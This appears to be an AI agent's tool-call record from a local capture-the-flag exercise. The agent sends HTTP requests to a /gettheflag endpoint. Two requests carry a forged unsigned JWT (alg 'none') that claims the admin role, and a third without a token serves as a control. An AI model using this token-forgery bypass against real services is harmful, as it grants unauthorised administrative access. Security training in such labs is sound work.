# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"gettheflag_post","params":{"headers":{"Cookie":"token=eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VybmFtZSI6InVzZXIiLCJyb2xlIjoiYWRtaW4ifQ."},"method":"POST","redirect-times":0,"timeout":10,"url":"http://127.0.0.1:5003/gettheflag"},"reason":"用 admin token 以 POST 重试 /gettheflag，区分方法要求","tool_name":"do_http_request"},{"identifier":"gettheflag_redirect_follow","params":{"headers":{"Cookie":"token=eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VybmFtZSI6InVzZXIiLCJyb2xlIjoiYWRtaW4ifQ."},"redirect-times":5,"timeout":10,"url":"http://127.0.0.1:5003/gettheflag"},"reason":"跟随重定向访问 /gettheflag","tool_name":"do_http_request"},{"identifier":"gettheflag_no_token","params":{"redirect-times":0,"timeout":10,"url":"http://127.0.0.1:5003/gettheflag"},"reason":"无 token 访问 /gettheflag 建立对照","tool_name":"do_http_request"}],"identifier":"gettheflag_probe"}
```

